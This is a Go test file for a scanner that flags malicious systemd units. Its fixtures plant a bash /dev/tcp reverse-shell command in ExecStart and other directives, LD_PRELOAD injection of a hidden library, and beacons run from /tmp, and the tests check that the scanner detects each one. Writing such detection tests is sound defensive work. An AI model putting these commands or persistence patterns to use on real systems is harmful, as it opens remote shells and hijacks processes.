/*
©AngelaMos | 2026
systemd_test.go

Tests for the systemd unit scanner

testdataDir finds the fixtures of all scanner tests through the path of this
file, so those tests fail with go test -trimpath.

Tests:
  Suspicious commands, watched paths and preloaded libraries are found
  Units are read with the continued lines, comments and line ends of systemd
  Linked units and drop-ins are followed, and other files are left out
  A masked unit gives no finding, but one that was just written does
  All directories are read, and a linked one goes by its usual name
  An environment file that two units name is reported once

Connects to:
  systemd.go, envfile.go - the code under test
  helpers_test.go - plants the files and compares the findings
  scanner_test.go - uses testdataDir() as well
*/

package scanner

import (
	"os"
	"path/filepath"
	"runtime"
	"testing"
)

func testdataDir() string {
	_, file, _, _ := runtime.Caller(0)
	return filepath.Join(
		filepath.Dir(file),
		"..", "..", "testdata",
	)
}

func TestSystemdScanner_Fixtures(t *testing.T) {
	tests := []struct {
		fixture string
		want    []string
	}{
		{fixture: "clean-service.service"},
		{
			fixture: "suspicious-service.service",
			want: []string{
				"HIGH Suspicious ExecStart: download-and-execute chain",
				"MEDIUM Suspicious ExecStartPre: " +
					"temporary directory reference",
			},
		},
		{fixture: "timer-backdoor.timer"},
		{
			fixture: "watch-beacon.path",
			want: []string{
				"MEDIUM Suspicious PathExists: " +
					"temporary directory reference",
			},
		},
	}

	for _, tt := range tests {
		t.Run(tt.fixture, func(t *testing.T) {
			assertFixture(
				t, &SystemdScanner{},
				"/etc/systemd/system/"+tt.fixture,
				"systemd/"+tt.fixture, tt.want...,
			)
		})
	}
}

func TestSystemdScanner_ReadsOnlyUnitsAndDropIns(t *testing.T) {
	tree := t.TempDir()
	for _, path := range []string{
		"x.service.bak",
		"x.service.d/override.conf.bak",
		"multi-user.target.wants/override.conf",
	} {
		plantFile(
			t, tree, "/etc/systemd/system/"+path,
			"[Service]\nExecStart=/tmp/x\n",
		)
	}

	assertTitles(t, scanTree(t, &SystemdScanner{}, tree))
}

func TestSystemdScanner_WatchedPaths(t *testing.T) {
	for _, key := range []string{
		"PathExists",
		"PathExistsGlob",
		"PathChanged",
		"PathModified",
		"DirectoryNotEmpty",
	} {
		t.Run(key, func(t *testing.T) {
			tree := t.TempDir()
			plantFile(
				t, tree, "/etc/systemd/system/x.path",
				"[Path]\n"+key+"=/tmp/.x\n"+
					key+"=/run/systemd/ask-password\n",
			)

			assertTitles(
				t, scanTree(t, &SystemdScanner{}, tree),
				"MEDIUM Suspicious "+key+
					": temporary directory reference",
			)
		})
	}
}

func TestSystemdScanner_TechniquePerUnitType(t *testing.T) {
	for unit, want := range map[string]string{
		"x.service":                 "T1543.002",
		"x.service.d/override.conf": "T1543.002",
		"x.socket":                  "T1543.002",
		"x.path":                    "T1543.002",
		"x.timer":                   "T1053.006",
	} {
		t.Run(unit, func(t *testing.T) {
			tree := t.TempDir()
			plantWritable(t, tree, "/etc/systemd/system/"+unit)

			findings := scanTree(t, &SystemdScanner{}, tree)
			assertTitles(t, findings, "MEDIUM World-writable unit file")
			if len(findings) == 1 && findings[0].MITRE != want {
				t.Errorf(
					"technique = %s, want %s", findings[0].MITRE, want,
				)
			}
		})
	}
}

func TestSystemdScanner_RecentlyModified(t *testing.T) {
	tree := t.TempDir()
	writeTestFile(t, plantParent(
		t, tree, "/etc/systemd/system/app.service",
	), "")

	assertTitles(
		t, scanTree(t, &SystemdScanner{}, tree),
		"MEDIUM Recently modified unit file",
	)
}

func TestSystemdScanner_MaskedUnit(t *testing.T) {
	tree := t.TempDir()
	plantLink(
		t, tree, "/etc/systemd/system/cups.service", os.DevNull,
	)

	assertTitles(t, scanTree(t, &SystemdScanner{}, tree))
}

func TestSystemdScanner_LinkedUnit(t *testing.T) {
	tree := t.TempDir()
	plantLink(
		t, tree, "/etc/systemd/system/app.service",
		"/opt/app/app.service",
	)
	plantFile(
		t, tree, "/opt/app/app.service",
		"[Service]\nExecStart=/tmp/.hidden/beacon\n",
	)

	assertTitles(
		t, scanTree(t, &SystemdScanner{}, tree),
		"MEDIUM Suspicious ExecStart: temporary directory reference",
	)
}

func TestSystemdScanner_LinkedDropIns(t *testing.T) {
	tree := t.TempDir()
	plantLink(
		t, tree, "/etc/systemd/system/sshd.service.d", "/opt/app",
	)
	plantFile(
		t, tree, "/opt/app/override.conf",
		"[Service]\nEnvironment=LD_PRELOAD=/usr/lib/.x.so\n",
	)

	assertTitles(
		t, scanTree(t, &SystemdScanner{}, tree),
		"CRITICAL Suspicious Environment: LD_PRELOAD manipulation",
	)
}

func TestSystemdScanner_UnitSyntax(t *testing.T) {
	const (
		service = "/etc/systemd/system/x.service"
		shell   = "'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'\n"
		found   = "CRITICAL Suspicious ExecStart: reverse shell pattern"
	)

	tests := []struct {
		name    string
		path    string
		content string
		want    []string
	}{
		{
			name:    "blanks around the equals sign",
			path:    service,
			content: "[Service]\n  ExecStart = /bin/bash -c " + shell,
			want:    []string{found},
		},
		{
			name:    "command on a continuation line",
			path:    service,
			content: "[Service]\nExecStart=/bin/bash \\\n  -c " + shell,
			want:    []string{found},
		},
		{
			name: "comments inside a continued command",
			path: service,
			content: "[Service]\nExecStart=/bin/bash \\\n" +
				"# one\n; two\n  -c " + shell,
			want: []string{found},
		},
		{
			name: "lines that end in a carriage return",
			path: service,
			content: "[Service]\rType=oneshot\r" +
				"ExecStart=/bin/bash -c " + shell,
			want: []string{found},
		},
		{
			name: "lines that end in a null byte",
			path: service,
			content: "[Service]\x00Type=oneshot\x00" +
				"ExecStart=/bin/bash -c " + shell,
			want: []string{found},
		},
		{
			name: "directive after a backslash that continues nothing",
			path: service,
			content: "[Unit]\nDescription=C:\\\\\n" +
				"[Service]\nEnvironment=A=b\\\\\n" +
				"ExecStart=/bin/bash -c " + shell,
			want: []string{found},
		},
		{
			name:    "condition that runs before the service",
			path:    service,
			content: "[Service]\nExecCondition=/bin/bash -c " + shell,
			want: []string{
				"CRITICAL Suspicious ExecCondition: reverse shell pattern",
			},
		},
		{
			name:    "command of a socket unit",
			path:    "/etc/systemd/system/x.socket",
			content: "[Socket]\nExecStopPre=/bin/bash -c " + shell,
			want: []string{
				"CRITICAL Suspicious ExecStopPre: reverse shell pattern",
			},
		},
		{
			name:    "directory the programs are looked up in",
			path:    service,
			content: "[Service]\nExecSearchPath=/tmp/.x:/usr/bin\n",
			want: []string{
				"MEDIUM Suspicious ExecSearchPath: " +
					"temporary directory reference",
			},
		},
		{
			name: "preloaded library in a drop-in",
			path: "/etc/systemd/system/sshd.service.d/x.conf",
			content: "[Service]\n" +
				"Environment=\"LD_PRELOAD=/usr/lib/.x.so\"\n",
			want: []string{
				"CRITICAL Suspicious Environment: LD_PRELOAD manipulation",
			},
		},
		{
			name:    "environment file in a temp directory",
			path:    service,
			content: "[Service]\nEnvironmentFile=-/tmp/.env\n",
			want: []string{
				"MEDIUM Suspicious EnvironmentFile: " +
					"temporary directory reference",
			},
		},
		{
			name: "text that runs nothing",
			path: service,
			content: "[Unit]\nDescription=ExecStart=/tmp/x\n" +
				"[Service]\n#ExecStart=/tmp/x\n;ExecStart=/tmp/x\n" +
				"WorkingDirectory=/tmp/x\n",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tree := t.TempDir()
			plantFile(t, tree, tt.path, tt.content)

			assertTitles(
				t, scanTree(t, &SystemdScanner{}, tree), tt.want...,
			)
		})
	}
}

func TestSystemdScanner_EnvironmentFileOfTwoUnits(t *testing.T) {
	const (
		unit = "[Service]\nEnvironmentFile=-/etc/default/ssh\n"
		file = "/etc/default/ssh"
	)

	tree := t.TempDir()
	plantFile(t, tree, "/usr/lib/systemd/system/ssh.service", unit)
	plantFile(t, tree, "/usr/lib/systemd/system/ssh@.service", unit)
	plantFile(
		t, tree, file,
		"# LD_PRELOAD=/usr/lib/x.so\nLD_PRELOAD=/usr/lib/.x.so\n",
	)

	findings := scanTree(t, &SystemdScanner{}, tree)
	assertTitles(t, findings, "CRITICAL LD_PRELOAD manipulation")
	if len(findings) == 1 && findings[0].Path != file {
		t.Errorf("path = %q, want %q", findings[0].Path, file)
	}
}

func TestSystemdScanner_EveryUnitDirectory(t *testing.T) {
	const (
		unit  = "[Service]\nExecStart=/tmp/.hidden/beacon\n"
		found = "MEDIUM Suspicious ExecStart: " +
			"temporary directory reference"
	)

	for _, dir := range []string{
		"/etc/systemd/system.control",
		"/etc/systemd/system",
		"/etc/systemd/system.attached",
		"/run/systemd/system",
		"/usr/local/lib/systemd/system",
		"/usr/lib/systemd/system",
		"/lib/systemd/system",
		"/etc/xdg/systemd/user",
		"/etc/systemd/user",
		"/run/systemd/user",
		"/usr/local/share/systemd/user",
		"/usr/share/systemd/user",
		"/usr/local/lib/systemd/user",
		"/usr/lib/systemd/user",
		"/home/a/.config/systemd/user.control",
		"/home/a/.config/systemd/user",
		"/home/a/.local/share/systemd/user",
	} {
		t.Run(dir, func(t *testing.T) {
			tree := t.TempDir()
			plantFile(t, tree, dir+"/x.service", unit)

			assertTitles(
				t, scanTree(t, &SystemdScanner{}, tree), found,
			)
		})
	}

	for _, tt := range []struct{ link, target, usual string }{
		{
			link:   "/lib",
			target: "usr/lib",
			usual:  "/usr/lib/systemd/system/x.service",
		},
		{
			link:   "/etc/xdg/systemd/user",
			target: "../../systemd/user",
			usual:  "/etc/systemd/user/x.service",
		},
	} {
		t.Run("reached through "+tt.link, func(t *testing.T) {
			tree := t.TempDir()
			plantFile(t, tree, tt.usual, unit)
			plantLink(t, tree, tt.link, tt.target)

			findings := scanTree(t, &SystemdScanner{}, tree)
			assertTitles(t, findings, found)
			if len(findings) == 1 && findings[0].Path != tt.usual {
				t.Errorf(
					"path = %s, want %s", findings[0].Path, tt.usual,
				)
			}
		})
	}
}
